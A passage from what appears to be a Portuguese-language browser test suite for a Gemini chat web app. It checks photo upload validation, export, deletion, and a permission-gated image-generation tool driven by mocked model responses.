  await escolher(ARQ.foto);
  await esperar(nav, `document.querySelectorAll("#anexos .anexo").length === 1 && ${SEM_FILA}`, 20000);
  await fila(nav, { sse: ['A mesma foto de antes.'] });
  await enviar(nav, '');
  const indice = await js(nav, 'GeminiWebBase.dados.ler("fotos")');
  assert.ok(!indice.some((e) => e.id === SOLTA), 'a solta de ninguém saiu do índice');
  assert.ok(!(await fotosGuardadas()).includes(`foto:${SOLTA}`), 'e do armazenamento');
  assert.deepEqual(indice.map((e) => e.conversa), [dona, dona, dona], 'a que a conversa mostra voltou a ser dela, e a nova também é');
  assert.deepEqual(indice.map((e) => e.em), [...indice.map((e) => e.em)].sort((a, b) => a - b), 'na ordem da idade');
  assert.equal((await fotosGuardadas()).length, 3);

  // 6) o tipo vem dos bytes: o vídeo é recusado na bandeja (pelo tipo) e o vídeo com nome de foto, pelos bytes
  await escolher(ARQ.video, ARQ.disfarcado);
  await esperar(nav, `document.querySelectorAll("#anexos .anexo").length === 2 && ${SEM_FILA}`, 20000);
  b = await bandeja();
  assert.deepEqual(b.map((x) => x.estado), ['erro', 'erro'], JSON.stringify(b));
  assert.equal(b[0].texto, 'na versão web, só fotos (vídeo e áudio: no gemini-code do celular)');
  assert.equal(b[1].texto, 'na versão web, só fotos: vídeo é no gemini-code do celular (no Termux)');
  await js(nav, 'document.querySelectorAll("#anexos .anexo-tirar").forEach((x) => x.click())');
  assert.deepEqual(await bandeja(), []);
  // pela API, o que não é foto e o que não abre: o motivo em português, nada guardado
  const mandarArquivo = (bytes, nome) => js(nav, `GeminiWebApi.pedir("/api/enviar", { arquivo: new File([new Uint8Array(${JSON.stringify([...bytes])})], ${JSON.stringify(nome)}), tipo: "image/jpeg" }).then(async (r) => [r.status, (await r.json()).erro])`);
  const HEIC = Buffer.concat([Buffer.from([0, 0, 0, 0x18]), Buffer.from('ftypheic\0\0\0\0mif1heic', 'latin1'), Buffer.alloc(120, 3)]);
  const ESTRAGADA = Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xdb, 0, 0x43]), Buffer.alloc(200, 0x5a)]);
  assert.deepEqual(await mandarArquivo(Buffer.from('olá, isto é um texto e não uma foto'), 'nota.jpg'), [415, 'isso não é uma foto que eu conheça: mande JPEG, PNG, WebP, GIF, BMP, HEIC ou AVIF']);
  assert.deepEqual(await mandarArquivo(HEIC, 'IMG_0002.HEIC'), [415, 'este navegador não abre fotos HEIC (o formato do iPhone): mande pelo Safari, ou no iPhone use Ajustes > Câmera > Formatos > "Mais Compatível"']);
  assert.deepEqual(await mandarArquivo(ESTRAGADA, 'estragada.jpg'), [415, 'o navegador não conseguiu abrir essa foto (ela pode estar estragada)']);
  assert.deepEqual(await mandarArquivo(Buffer.alloc(0), 'vazia.jpg'), [400, 'o arquivo está vazio']);
  // uma foto que não veio do /api/enviar desta página não vai
  const falsa = await js(nav, 'GeminiWebApi.pedir("/api/conversa", { texto: "olha", anexos: ["foto_0123456789abcdef"] }).then(async (r) => [r.status, (await r.json()).erro])');
  assert.deepEqual(falsa, [400, 'foto desconhecida ou demais: escolha a foto de novo (a foto escolhida fica só nesta página até a mensagem ir)']);
  // 7) o conselho avalia só a ideia escrita
  const pronta = await js(nav, `GeminiWebApi.pedir("/api/enviar", { arquivo: new File([new Uint8Array(${JSON.stringify([...jpeg])})], "ideia.jpg"), tipo: "image/jpeg" }).then((r) => r.json())`);
  assert.equal(pronta.ok, true);
  assert.match(pronta.id, /^foto_[a-f0-9]{16}$/);
  assert.deepEqual([pronta.nome, pronta.largura, pronta.altura], ['ideia.jpg', 300, 100], 'sem EXIF, deitada como veio');
  const conselho = await js(nav, `GeminiWebApi.pedir("/api/conversa", { texto: "Abrir uma padaria artesanal no bairro, com pão de fermentação natural e entrega de bicicleta.", conselho: { objetivo: "negocio" }, anexos: [${JSON.stringify(pronta.id)}] }).then(async (r) => [r.status, (await r.json()).erro])`);
  assert.deepEqual(conselho, [400, 'o conselho avalia só a ideia escrita: tire as fotos']);
  assert.equal((await fotosGuardadas()).length, 3, 'nada guardado pelos recusados');

  // 8) exportar leva as fotos pelo nome; apagar a conversa apaga as fotos dela (e a /api/midia não serve mais nenhuma)
  await esperar(nav, 'document.querySelectorAll("#lista-conversas .item-conversa").length === 1');
  const menu = async (acao) => {
    await js(nav, 'document.querySelector("#lista-conversas .item-conversa .menu-conversa").click()');
    await esperar(nav, 'document.getElementById("dlg-conversa").open');
    await js(nav, `document.querySelector('#dlg-conversa button[value="${acao}"]').click()`);
    await esperar(nav, '!document.getElementById("dlg-conversa").open');
  };
  await js(nav, 'window.__md = null; const criarUrl = URL.createObjectURL; URL.createObjectURL = (b) => { if (b && /markdown/.test(b.type)) b.text().then((t) => { window.__md = t; }); return criarUrl.call(URL, b); }');
  await menu('exportar');
  await esperar(nav, 'typeof window.__md === "string"');
  const md = await js(nav, 'window.__md');
  assert.ok(md.includes('(foto: IMG_0001.jpg)') && md.includes('(foto: transparente.png)'), md);
  assert.doesNotMatch(md, /foto_[a-f0-9]{16}|\/9j\/|iVBORw0KGgo/, 'nem os ids, nem os bytes');
  const ids = (await fotosGuardadas()).map((k) => k.slice('foto:'.length));
  const statusDa = (id) => js(nav, `GeminiWebApi.pedir("/api/midia", { id: ${JSON.stringify(id)} }).then((r) => r.status)`);
  for (const id of ids) assert.equal(await statusDa(id), 200, id);
  await js(nav, 'window.confirm = () => true');
  await menu('apagar');
  await esperar(nav, 'document.querySelectorAll("#lista-conversas .item-conversa").length === 0');
  const fim = Date.now() + 10000;
  while ((await fotosGuardadas()).length && Date.now() < fim) await new Promise((r) => setTimeout(r, 100));
  assert.deepEqual(await fotosGuardadas(), [], 'as fotos da conversa apagada saem do armazenamento');
  assert.deepEqual(await lerLoja(nav, 'dados', 'fotos').then((x) => x && x.cifrado), 2, 'o índice fica, vazio e cifrado');
  for (const id of ids) assert.equal(await statusDa(id), 404, `${id} depois de apagar a conversa`);
  assert.deepEqual(await js(nav, 'window.__erros'), []);
});

test('Gemini Code Web no navegador (v0.101.0): mudar com IA a foto da pessoa (e a imagem criada) — criar_imagem com o nome: a pergunta diz e mostra a foto, ela vai antes da descrição (sem proporção, a da foto), o nome é achado sem maiúsculas e sem extensão, a imagem criada se muda pelo nome que o resultado disse, e o nome que não está na conversa, mais de 3 fotos e a foto que não está mais guardada são ditos para a IA', { skip: pular, timeout: 300000 }, async (t) => {
  const base = await servir(t);
  const nav = await abrir(`${base}/web#chave`);
  t.after(() => nav.fechar());
  await guardarChave(nav, base);
  await js(nav, 'document.querySelector(".aba[data-aba=ajustes]").click()');
  await js(nav, 'if (document.getElementById("melhorar").checked) document.getElementById("melhorar").click()'); // um pedido a menos por fala
  await ir(nav, `${base}/`);
  await esperar(nav, 'document.readyState === "complete" && !document.querySelector(".msg-chave")');

  const jpeg = await bytesDaPagina(nav, '(() => { const c = new OffscreenCanvas(300, 200); const x = c.getContext("2d"); x.fillStyle = "#3366cc"; x.fillRect(0, 0, 300, 200); x.fillStyle = "#ffcc00"; x.beginPath(); x.arc(150, 100, 60, 0, 7); x.fill(); return c.convertToBlob({ type: "image/jpeg", quality: 0.9 }); })()');
  const ARQ = path.join(HOME, 'Praia.JPG');
  fs.writeFileSync(ARQ, jpeg);
  const ASSINATURA = 'YXNzaW5hdHVyYS1kby1wZW5zYW1lbnRv';
  const chamada = (id, args) => ({ functionCall: { name: 'criar_imagem', args, id }, thoughtSignature: ASSINATURA });
  const deImagem = async (desde) => (await pedidos(nav)).slice(desde).filter((p) => p.url.includes(':generateContent') && /banana|-image/.test(p.url));
  const mandar = (t) => js(nav, `document.getElementById('texto').value = ${JSON.stringify(t)}; document.getElementById('form').requestSubmit()`);
  const CARTAO_ABERTO = 'Boolean(document.querySelector(".msg-pergunta .cartao-botoes"))';
  const textoDoCartao = () => js(nav, '[...document.querySelectorAll(".msg-pergunta .cartao-texto")].at(-1).textContent');
  const tocar = (rotulo) => js(nav, `[...document.querySelectorAll(".msg-pergunta .cartao-botoes button")].find((b) => b.textContent === ${JSON.stringify(rotulo)}).click()`);
  const cartoes = () => js(nav, 'document.querySelectorAll(".msg-pergunta").length');
  const resultados = (p) => p.corpo.contents.at(-1).parts.map((x) => x.functionResponse && [x.functionResponse.id, x.functionResponse.response.resultado || x.functionResponse.response.erro]);

  // 1) a foto vai pelo clipe com o pedido; a IA chama criar_imagem com "praia" (o nome sem maiúsculas e sem extensão)
  await escolherArquivos(nav, '#arquivo', ARQ);
  await esperar(nav, '(() => { const a = document.querySelector("#anexos .anexo"); return a && a.dataset.estado === "pronto"; })()', 20000);
  assert.equal(await js(nav, 'document.querySelector("#anexos .anexo-nome").textContent'), 'Praia.jpg', 'a extensão do formato em que ela ficou');
  let antes = (await pedidos(nav)).length;
  const DESCRICAO = 'a mesma cena, só o sol amarelo, sem o fundo azul';
  await fila(nav, { sse: ['Vou tirar o fundo.', { partes: [chamada('e1', { descricao: DESCRICAO, fotos: ['praia'], fundo: 'transparente' })] }] }, { sse: ['Pronto: tirei o fundo.'] });
  await mandar('tira o fundo azul dessa foto');
  await esperar(nav, CARTAO_ABERTO, 30000);
  // a pergunta diz a foto, o modelo, o tamanho (sem proporção: a da foto) e o preço, e mostra a foto
  const pergunta = await textoDoCartao();
  assert.match(pergunta, /^Criar uma imagem com IA a partir de "Praia\.jpg": "a mesma cena, só o sol amarelo, sem o fundo azul"\nNano Banana 3, 2K, fundo transparente — cerca de US\$ \d+,\d\d no plano pago\.\n"Praia\.jpg" vai junto do pedido e fica como está \(a imagem nova aparece na conversa\)\.\n/, pergunta);
  await esperar(nav, '(() => { const i = document.querySelector(".msg-pergunta figure.midia-imagem img"); return i && i.complete && i.naturalWidth > 0; })()', 20000);
  assert.deepEqual(await js(nav, '(() => { const f = document.querySelector(".msg-pergunta figure.midia-imagem"); return [f.querySelector(".midia-nome").textContent, f.querySelector("img").naturalWidth, f.querySelector("img").naturalHeight]; })()'), ['Praia.jpg', 300, 200]);
  // a pergunta com a foto passa na mesma auditoria das páginas (contraste, alvos de toque, nomes, ids, imagens)
  assert.deepEqual(await js(nav, `(${require('./auditoriaPagina').auditar.toString()})()`), [], 'a auditoria com o cartão aberto');
  assert.equal((await deImagem(antes)).length, 0, 'nenhuma imagem pedida antes de a pessoa permitir');
  const doChat = (await streams(nav, antes))[0].corpo.contents.at(-1).parts;
  assert.deepEqual(doChat.map((p) => p.text || p.inlineData.mimeType), ['[foto que a pessoa mandou: "Praia.jpg"]', 'image/jpeg', 'tira o fundo azul dessa foto']);
  assert.ok(/fotos/.test(JSON.stringify((await streams(nav, antes))[0].corpo.tools)), 'a ferramenta diz como usar as fotos');
  await tocar('Permitir');
  await esperar(nav, PRONTO, 60000);
  // o pedido ao Nano Banana 3: a mesma foto que a IA do chat viu, antes da descrição; sem proporção (a da foto)
  const im = await deImagem(antes);
  assert.equal(im.length, 1);
  assert.equal(im[0].url, 'https://generativelanguage.googleapis.com/v1beta/models/gemini-nano-banana-3:generateContent');
  assert.equal(im[0].chave, CHAVE);
  assert.deepEqual(im[0].corpo.contents, [{ role: 'user', parts: [{ inlineData: { mimeType: 'image/jpeg', data: doChat[1].inlineData.data } }, { text: DESCRICAO }] }]);
  assert.equal(im[0].corpo.generationConfig.imageConfig.aspectRatio, undefined, 'a proporção da foto');
  assert.equal(im[0].corpo.generationConfig.imageConfig.imageSize, '2K');
  assert.equal(im[0].corpo.generationConfig.imageConfig.background, 'TRANSPARENT');
  // o resultado diz a foto usada e o nome da imagem nova
  let ps = await streams(nav, antes);
  assert.equal(ps.length, 2);
  const [[, feito]] = resultados(ps[1]);
  const nomeDaNova = /^Imagem criada a partir de "Praia\.jpg" e mostrada na conversa: "(imagem-\d{8}-\d{6}(?:-\d+)?\.png)" \(Nano Banana 3, 2K\)\.$/.exec(feito);
  assert.ok(nomeDaNova, feito);
  await esperar(nav, '(() => { const i = document.querySelector(".msg-agente figure.midia-imagem img"); return i && i.complete && i.naturalWidth > 0; })()', 20000);
  assert.equal(await js(nav, 'document.querySelector(".msg-agente figure.midia-imagem .midia-nome").textContent'), nomeDaNova[1]);
  assert.equal((await respostas(nav)).at(-1), 'Pronto: tirei o fundo.');
  assert.equal(await js(nav, '[...document.querySelectorAll(".msg-pergunta .cartao-estado")].at(-1).textContent'), 'Você permitiu.');

  // 2) a imagem criada também se muda pelo nome; com "sempre", a próxima até esse preço não pergunta
  antes = (await pedidos(nav)).length;
  await fila(nav, { sse: [{ partes: [chamada('e2', { descricao: 'a mesma imagem, com o sol laranja', fotos: [nomeDaNova[1]], formato: 'quadrado' })] }] }, { sse: ['Mudei a cor.'] });
  await mandar('agora deixa o sol laranja');
  await esperar(nav, CARTAO_ABERTO, 30000);
  assert.match(await textoDoCartao(), new RegExp(`^Criar uma imagem com IA a partir de "${nomeDaNova[1].replace(/\./g, '\\.')}": "a mesma imagem, com o sol laranja"\\nNano Banana 3, 2K, 1:1 — `), 'com formato, a proporção pedida');
  await esperar(nav, '(() => { const i = [...document.querySelectorAll(".msg-pergunta")].at(-1).querySelector("figure.midia-imagem img"); return i && i.complete && i.naturalWidth > 0; })()', 20000);
  await js(nav, '(() => { const f = [...document.querySelectorAll(".msg-pergunta .cartao-outra")].at(-1); f.querySelector("input").value = "sempre"; f.requestSubmit(); })()');
  await esperar(nav, PRONTO, 60000);
  const im2 = await deImagem(antes);
  assert.equal(im2.length, 1);
  const [daNova] = im2[0].corpo.contents[0].parts;
  assert.equal(daNova.inlineData.mimeType, 'image/png');
  assert.equal(daNova.inlineData.data, PNG_DA_IA.toString('base64'), 'os bytes da imagem que o Nano Banana fez (da memória da página)');
  assert.equal(im2[0].corpo.generationConfig.imageConfig.aspectRatio, '1:1');
  ps = await streams(nav, antes);
  const segunda = new RegExp(`^Imagem criada a partir de "${nomeDaNova[1].replace(/\./g, '\\.')}" e mostrada na conversa: "(imagem-\\d{8}-\\d{6}(?:-\\d+)?\\.png)" \\(Nano Banana 3, 2K, 1:1\\)\\.$`).exec(resultados(ps[1])[0][1]);
  assert.ok(segunda, resultados(ps[1])[0][1]);
  assert.notEqual(segunda[1], nomeDaNova[1], 'a imagem nova tem outro nome (mesmo no mesmo segundo)');

  // 3) um nome que não está na conversa e mais de 3 fotos: nenhuma pergunta, nenhuma imagem; a IA fica sabendo por quê
  const antesDosCartoes = await cartoes();
  antes = (await pedidos(nav)).length;
  await fila(nav, { sse: [{ partes: [chamada('e3', { descricao: 'um gato', fotos: ['gato.png'] }), chamada('e4', { descricao: 'tudo junto', fotos: ['a', 'b', 'c', 'd'] })] }] }, { sse: ['Não achei essa foto.'] });
  await mandar('usa a foto do gato');
  await esperar(nav, PRONTO, 60000);
  assert.equal(await cartoes(), antesDosCartoes, 'nenhuma pergunta');
  assert.equal((await deImagem(antes)).length, 0, 'nenhuma imagem pedida');
  ps = await streams(nav, antes);
  assert.deepEqual(resultados(ps[1]), [
    ['e3', `não achei a foto "gato.png" nesta conversa. As fotos que a pessoa mandou: "Praia.jpg". As imagens que você criou: "${segunda[1]}", "${nomeDaNova[1]}".`],
    ['e4', 'no máximo 3 fotos por imagem.'],
  ]);
  assert.equal((await respostas(nav)).at(-1), 'Não achei essa foto.');

  // 4) depois de recarregar, a foto cujos bytes sumiram do cofre: o pedido do chat diz que ela não foi, e criar_imagem
  // diz para pedir a foto de novo (nada é pedido ao Google)
  await recarregar(nav);
  await esperar(nav, '(() => { const i = document.querySelector(".msg-voce figure.midia-imagem img"); return i && i.complete && i.naturalWidth > 0; })()', 20000);
  const idDaFoto = await js(nav, 'GeminiWebApi.pedir("/api/historico", {}).then((r) => r.json()).then((h) => h.mensagens.find((m) => m.quem === "voce").midias[0].id)');
  assert.match(idDaFoto, /^foto_[a-f0-9]{16}$/);
  await js(nav, `GeminiWebBase.dados.apagar(${JSON.stringify(`foto:${idDaFoto}`)})`);
  antes = (await pedidos(nav)).length;
  await fila(nav, { sse: [{ partes: [chamada('e5', { descricao: 'em preto e branco', fotos: ['Praia.jpg'] })] }] }, { sse: ['Ela não está mais aqui.'] });
  await mandar('e a da praia em preto e branco?');
  await esperar(nav, PRONTO, 60000);
  ps = await streams(nav, antes);
  assert.deepEqual(ps[0].corpo.contents[0].parts.map((p) => p.text), ['[foto que a pessoa mandou: "Praia.jpg" (a imagem não foi junto desta vez: passou do limite de fotos de um pedido ou não está mais guardada neste navegador; se precisar dela, peça para a pessoa mandar de novo)]', 'tira o fundo azul dessa foto']);
  assert.deepEqual(resultados(ps[1]), [['e5', 'a foto "Praia.jpg" não está mais guardada neste navegador: peça para a pessoa mandar de novo.']]);
  assert.equal((await deImagem(antes)).length, 0);
  assert.deepEqual(await js(nav, 'window.__erros'), []);
});
